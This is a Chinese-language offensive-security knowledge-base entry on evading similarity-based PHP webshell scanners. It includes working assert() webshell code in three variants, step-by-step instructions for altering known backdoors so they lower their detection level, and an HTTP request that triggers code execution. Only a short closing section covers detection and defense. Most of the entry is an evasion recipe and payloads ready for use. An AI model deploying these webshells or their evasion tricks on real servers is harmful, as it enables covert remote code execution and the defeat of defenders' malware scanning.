---
id: web-php-rce-webshell-similarity-sample-mutation-evasion
title: PHP WebShell 免杀：对已知后门做等价小改（$_REQUEST 换 $_GET、变量/参数改名）降低相似度，绕过样本库/相似度查杀
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-similarity-sample-mutation-evasion
tags:
- php
- webshell
- av-bypass
- static-scan
- similarity
- sample-evasion
- obfuscation
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1371
  verified_at: '2026-12-18T17:52:27+08:00'
  notes: 已对照原文与图片核对：function abc($x){@assert($x);} abc($_REQUEST['c']) 5 级已知后门、换 $_GET 后 1 级 assert后门、形参/参数改名后 1 级内藏assert后门均一致；样本库相似度（MD5/simhash/ssdeep）原理表述合理；dedup 候选均为 related，无同链重复。
url: /docs/web/php/rce/web-php-rce-webshell-similarity-sample-mutation-evasion/
draft: false
kb_aliases:
- 相似度查杀绕过
- 样本库相似度绕过
- 已知后门等价变形降级
- simhash ssdeep 绕过
- webshell 改名降风险
---

## 一句话结论

基于样本库/相似度的 webshell 静态查杀（MD5、simhash、ssdeep 等）只匹配已知样本形态；对同一个 assert 后门做不改变语义的等价小改——把 `$_REQUEST` 换成 `$_GET`，或把函数形参/参数名换成长串变量名——查杀级别即可从 5「已知后门」降到 1，脱出样本库命中：文本/结构相似度都容易用等价变形拉低，样本库查杀只能检出已知后门。

## 原理

- **已知后门样本匹配**：原文实测某静态查杀工具用 0–5 的风险级别给出判定。`function abc($x){ @assert($x); } abc($_REQUEST['c']);` 被判 5 级「已知后门」；它属于样本库里的已知一句话形态（变量追踪也把 $_REQUEST → assert 链追出来）。
- **$_REQUEST → $_GET**：仅把请求来源替换成 `$_GET`（`abc($_GET['c']);`），运行时行为不变（仍 assert 用户代码），但文本指纹/结构指纹与样本库不再匹配，级别降为 1「assert后门{参数:$x (未知内容)}」——从「已知后门」掉到低风险可疑。
- **变量/参数名拉长**：把形参与参数名换成超长名字（`function abc($xxxxxxxx...){ @assert($xxxxxxxx...); } abc($_REQUEST['cccc...']);`）同样降为 1「(内藏)assert后门{参数:$xxxxxx...}」；长名字同时干扰按长度/字符集/结构做的相似度（simhash、ssdeep 的模糊哈希）与正则。
- **为什么成立**：MD5 是一票否决式精确哈希，改一个字节即失效；simhash/ssdeep 按特征/分块做模糊相似度，对变量重命名、等价来源替换、空白/长度变化都敏感，只要相似度落到阈值下就不会被当成已知样本。另据原文，工具还会按「变量追踪」「固定结构」判定——变形只降级、不负责彻底隐身，真正绕过还要靠数据流/结构类手法（数组、类、回调、变量追踪欺骗等）。
- **代价与边界**：级别从 5 降到 1，仍被标「assert后门」——适用于以「已知后门」为最高优先级告警/自动隔离的流程；对 AST/语义分析引擎无效。

## 触发条件

- 静态查杀依赖样本库相似度匹配（MD5/simhash/ssdeep 等）与少量固定结构规则，且阈值取「已知后门」级。
- 目标 PHP 5.x/7.x（assert 字符串求值需 zend.assertions=1；PHP 7.1+ 动态字符串断言受限、8.0 移除）或改用 system/eval 等其他 sink。
- 攻击者已能把 webshell 写入 Web 目录；可访问并控制参数。

## 利用步骤

1. 取一份已被查杀的已知一句话（如 5 级「已知后门」的 `abc($_REQUEST['c'])` 形态）。
2. 做语义不变的小改：把 `$_REQUEST` 换成 `$_GET`/`$_POST`/`$_COOKIE`；把函数名、形参名、请求参数名改成长串或随机名；可再加空白/注释/换行。
3. 复扫确认级别从「已知后门」降到低风险（原文 5 → 1）。
4. 再叠加数组/类/回调/变量追踪欺骗等变形，把 1 级也降下去；请求 `?c=phpinfo();` 验证执行。

## PoC

```php
<?php
// 5 级「已知后门」样本
function abc($x){ @assert($x); }
abc($_REQUEST['c']);
?>
```

```php
<?php
// 仅把 $_REQUEST 换成 $_GET：降为 1 级「assert后门{参数:$x (未知内容)}」
function abc($x){ @assert($x); }
abc($_GET['c']);
?>
```

```php
<?php
// 形参/参数名拉长：1 级「(内藏)assert后门」
function abc($xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx){ @assert($xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx); }
abc($_REQUEST['cccccccccccccccccccccccccccccccc']);
?>
```

```http
GET /1.php?c=phpinfo(); HTTP/1.1
Host: target
```

## 变体与关联

- 等价变形家族（都能拉低相似度/打散结构）：变量来源替换（`$_REQUEST`→`$_GET`/`$_POST`）、标识符改名、空白/注释/换行、字符串拼接与编码（见 [[web-php-rce-webshell-string-not-dynamic-call-av-bypass]]、[[web-php-rce-webshell-invisible-char-variable-name-regex-bypass]]）。
- 进一步把 1 级降到 0 的结构类手法：[[web-php-rce-webshell-array-map-class-callable-evasion]]、[[web-php-rce-class-array-map-assert-webshell]]、[[web-php-rce-webshell-nested-block-magical-method-dshield-evasion]]、[[web-php-rce-webshell-variable-tracking-initial-constant-eval-evasion]]。
- 边界：相似度检测的阈值与算法（simhash/ssdeep/MD5 组合）决定了需要多大改动；AST/语义引擎可还原改名后的结构；动态行为检测不受影响。

## 检测与防御

- 检测：查杀侧先做规范化（标识符归一、大小写/空白无关化、超全局来源统一），再做结构/AST 指纹与相似度比对，不要只按原文哈希；对 classics 一句话家族（`function f($x){assert($x);} f($_GET[...])`）建立可变参数的结构规则。
- 防御：样本库 + AST 语义 + 行为/RASP 多层检测并用；`zend.assertions=-1`、升级 PHP 8+、`disable_functions`、上传目录禁解析、Web 目录只读与文件完整性监控。
